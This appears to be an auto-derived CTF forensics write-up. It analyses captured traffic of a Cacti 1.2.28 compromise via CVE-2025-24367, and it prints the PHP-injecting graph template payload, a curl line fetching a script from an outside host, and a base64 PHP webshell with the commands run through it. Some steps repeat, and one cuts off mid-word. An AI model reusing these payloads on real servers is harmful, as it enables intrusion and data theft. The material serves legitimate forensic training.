# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ED0AB096F39E9D7D`
> Repository: hackthebox/university-ctf-2025
> Original path: forensics/A Trail of Snow and Deception/README.md
> Source: https://github.com/hackthebox/university-ctf-2025/blob/9b92e41b064dcb366cb530282f6cd6bcb5e95522/forensics/A%20Trail%20of%20Snow%20and%20Deception/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** University CTF 2025
**Difficulty:** 

## Description

A Trail of Snow and Deception 5th 12 2025 Prepared By: Nauten Challenge Author: Nauten Difficulty: Easy Classification: Official

## Concept

Looking for recent CVE related to Cacti version 1.2.28 leads to CVE-2025-24367 Description of the vulnerability: Cacti is an open source performance and fault management framework. An authenticated Cacti user can abuse graph creation and graph template functionality to create arbitrary PHP scripts in the web root of the application, leading to remote code execution on the server. This vulnerability is fixed in 1.2.29. Answer: CVE-2025-24367

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Familiarity with analyzing network traffic
- Familiarity with analyzing PHP code
- Understanding the logic behind unknown attack vectors

## Tools

curl, python, strings, file, wireshark, tshark, cyberchef, docker

## Phases

### analysis: [1/7] What is the Cacti version in use? (e.g. 7.1.0)

The answer to this question can be obtained in different ways. On Wireshark apply frame contains "version"filter and follow the HTTP stream of one found packet. Search again (CTRL + F) in the window the string "version". In one of the HTTP responses it's possible to find data to reply to the answer: Answer: 1.2.28

Documented artifact:
Version 1.2.28 | (c) 2004-2025 - The Cacti Group

### analysis: [2/7] What is the set of credentials used to log in to the instance? (e.g., username:password)

Looking at POST requests obtained before: Focusing on this one: Answer: marnie.thistlewhip:Z4ZP_8QzKA

```bash
/cacti/index.php
/cacti/graph_templates.php?header=false
```

### analysis: [2/7] What is the set of credentials used to log in to the instance? (e.g., username:password) (command 2)

Looking at POST requests obtained before: Focusing on this one: Answer: marnie.thistlewhip:Z4ZP_8QzKA

Documented artifact:
POST /cacti/index.php HTTP/1.1
Host: monitor.tinselwick.htb
User-Agent: python-requests/2.32.3
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Cookie: Cacti=jn2tiefo4iqeer4up0br8p9sle
Content-Length: 145
Content-Type: application/x-www-form-urlencoded

__csrf_magic=sid%3A31f2e900cfdebb14d4e31670308d7efb2650f672%2C1764692067&action=login&login_username=marnie.thistlewhip&login_password=Z4ZP_8QzKA

### exploitation: [3/7] Three malicious PHP files are involved in the attack. In order of appearance in the network stream, what are they? (e.g., file1.php,file2.php,file3.php)

Looking at previously found requests it's possible to notice 3 suspicious files: Answer: JWUA5a1yj.php,ornF85gfQ.php,f54Avbg4.php

```bash
/cacti/JWUA5a1yj.php
/cacti/ornF85gfQ.php
/cacti/f54Avbg4.php
```

### exploitation: [4/7] What file gets downloaded using curl during exploitation process? (e.g. filename)

On Wireshark apply frame contains "curl" filter and follow the stream of the first found packet to find this request: Apply URL-decode on POST content: The payload is: So the filename that gets downloaded is "bash" and saved with the same name on the remote server. Answer: bash

Documented artifact:
POST /cacti/graph_templates.php?header=false HTTP/1.1
Host: monitor.tinselwick.htb
User-Agent: python-requests/2.32.3
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Cookie: Cacti=jn2tiefo4iqeer4up0br8p9sle
Content-Length: 895
Content-Type: application/x-www-form-urlencoded

__csrf_magic=sid%3A31f2e900cfdebb14d4e31670308d7efb2650f672%2C1764692067&name=Unix+-+Logged+in+Users&graph_template_id=226&graph_template_graph_id=226&save_component_template=1&title=%7Chost_description%7C+-+Logged+in+Users&vertical_label=percent&image_format_id=3&height=200&width=700&base_value=1000&slope_mode=on&auto_scale=on&auto_scale_opts=2&auto_scale_rigid=on&upper_limit=100&lower_limit=0&unit_value=&unit_exponent_value=&unit_length=&right_axis=&right_axis_label=XXX%0Acreate+my.rrd+--step+300+DS%3Atemp%3AGAUGE%3A600%3A-273%3A5000+RRA%3AAVERAGE%3A0.5%3A1%3A1200%0Agraph+JWUA5a1yj.php+-s+now+-a+CSV+DEF%3Aout%3Dmy.rrd%3Atemp%3AAVERAGE+LINE1%3Aout%3A%3C%3F%3D%60curl%5Cx2010.10.0.1%2Fbash%5Cx20-o%5Cx20bash%60%3B%3F%3E%0A&right_axis_format=0&right_axis_formatter=0&left_axis_formatter=0&auto_padding=on&tab_width=30&legend_position=0&legend_direction=0&rrdtool_version=1.7.2&action=save

### exploitation: [4/7] What file gets downloaded using curl during exploitation process? (e.g. filename) (command 2)

On Wireshark apply frame contains "curl" filter and follow the stream of the first found packet to find this request: Apply URL-decode on POST content: The payload is: So the filename that gets downloaded is "bash" and saved with the same name on the remote server. Answer: bash

Documented artifact:
__csrf_magic=sid:31f2e900cfdebb14d4e31670308d7efb2650f672,1764692067&name=Unix+-+Logged+in+Users&graph_template_id=226&graph_template_graph_id=226&save_component_template=1&title=|host_description|+-+Logged+in+Users&vertical_label=percent&image_format_id=3&height=200&width=700&base_value=1000&slope_mode=on&auto_scale=on&auto_scale_opts=2&auto_scale_rigid=on&upper_limit=100&lower_limit=0&unit_value=&unit_exponent_value=&unit_length=&right_axis=&right_axis_label=XXX
create+my.rrd+--step+300+DS:temp:GAUGE:600:-273:5000+RRA:AVERAGE:0.5:1:1200
graph+JWUA5a1yj.php+-s+now+-a+CSV+DEF:out=my.rrd:temp:AVERAGE+LINE1:out:
&right_axis_format=0&right_axis_formatter=0&left_axis_formatter=0&auto_padding=on&tab_width=30&legend_position=0&legend_direction=0&rrdtool_version=1.7.2&action=save

### exploitation: [4/7] What file gets downloaded using curl during exploitation process? (e.g. filename) (command 3)

On Wireshark apply frame contains "curl" filter and follow the stream of the first found packet to find this request: Apply URL-decode on POST content: The payload is: So the filename that gets downloaded is "bash" and saved with the same name on the remote server. Answer: bash

```bash
curl\x2010.10.0.1/bash\x20-o\x20bash
```

### analysis: [5/7] What is the name of the variable in one of the three malicious PHP files that stores the result of the executed system command? (e.g., $q5ghsA)

On Wireshark, File -> Export Objects -> HTTP -> bash The file content is: After applying base64 decode operation: This is the line to focus on: The output of executed command gets stored inside $a54vag variable. Answer: $a54vag

```bash
#!/bin/bash
echo PD9waHAgJEE0Z1ZhR3pIID0gImtGOTJzTDBwUXc4ZVR6MTdhQjR4TmM5VlVtM3lIZDZHIjskQTRnVmFSbVYgPSAicFo3cVIxdEx3OERmM1hiSyI7JEE0Z1ZhWHpZID0gYmFzZTY0X2RlY29kZSgkX0dFVFsicSJdKTskYTU0dmFnID0gc2hlbGxfZXhlYygkQTRnVmFYelkpOyRBNGdWYVFkRiA9IG9wZW5zc2xfZW5jcnlwdCgkYTU0dmFnLCJBRVMtMjU2LUNCQyIsJEE0Z1ZhR3pILE9QRU5TU0xfUkFXX0RBVEEsJEE0Z1ZhUm1WKTtlY2hvIGJhc2U2NF9lbmNvZGUoJEE0Z1ZhUWRGKTsgPz4=|base64 --decode > f54Avbg4.php
```

**Expected:** output of executed command gets stored inside $a54vag variable.

### analysis: [5/7] What is the name of the variable in one of the three malicious PHP files that stores the result of the executed system command? (e.g., $q5ghsA) (command 2)

On Wireshark, File -> Export Objects -> HTTP -> bash The file content is: After applying base64 decode operation: This is the line to focus on: The output of executed command gets stored inside $a54vag variable. Answer: $a54vag

**Expected:** output of executed command gets stored inside $a54vag variable.

### analysis: [5/7] What is the name of the variable in one of the three malicious PHP files that stores the result of the executed system command? (e.g., $q5ghsA) (command 3)

On Wireshark, File -> Export Objects -> HTTP -> bash The file content is: After applying base64 decode operation: This is the line to focus on: The output of executed command gets stored inside $a54vag variable. Answer: $a54vag

```php
$a54vag = shell_exec($A4gVaXzY);
```

**Expected:** output of executed command gets stored inside $a54vag variable.

### analysis: [6/7] What is the system machine hostname? (e.g. server01)

At this point it's clear that the final file of the attack is f54Avbg4.php and it's used to execute command on the system using parameter q in GET request, so focus on these requests: Applying base64 decode on q values: Apply the Wireshark filter http.request.uri contains "f54Avbg4" and extract all encrypted strings contained in the HTTP responses. These are encrypted using the previously identified PHP code that uses AES-256-CBC, so apply the corresponding recipes in CyberChef, providing the Ke

```bash
/cacti/f54Avbg4.php?q=aWQ=
/cacti/f54Avbg4.php?q=aG9zdG5hbWU=
/cacti/f54Avbg4.php?q=cHdk
/cacti/f54Avbg4.php?q=bHMgLWxh
/cacti/f54Avbg4.php?q=bHMgLWxhIGluY2x1ZGUv
/cacti/f54Avbg4.php?q=Y2F0IGluY2x1ZGUvY29uZmlnLnBocA==
```

**Expected:** output is tinselmon01.

### analysis: [6/7] What is the system machine hostname? (e.g. server01) (command 2)

At this point it's clear that the final file of the attack is f54Avbg4.php and it's used to execute command on the system using parameter q in GET request, so focus on these requests: Applying base64 decode on q values: Apply the Wireshark filter http.request.uri contains "f54Avbg4" and extract all encrypted strings contained in the HTTP responses. These are encrypted using the previously identified PHP code that uses AES-256-CBC, so apply the corresponding recipes in CyberChef, providing the Ke

Documented artifact:
id
hostname
pwd
ls -la
ls -la include/
cat include/config.php

**Expected:** output is tinselmon01.

## Source

- Repository: `hackthebox/university-ctf-2025`
- Path: `forensics/A Trail of Snow and Deception/README.md`
- Commit: `9b92e41b064dcb366cb530282f6cd6bcb5e95522`
- URL: https://github.com/hackthebox/university-ctf-2025/blob/9b92e41b064dcb366cb530282f6cd6bcb5e95522/forensics/A%20Trail%20of%20Snow%20and%20Deception/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
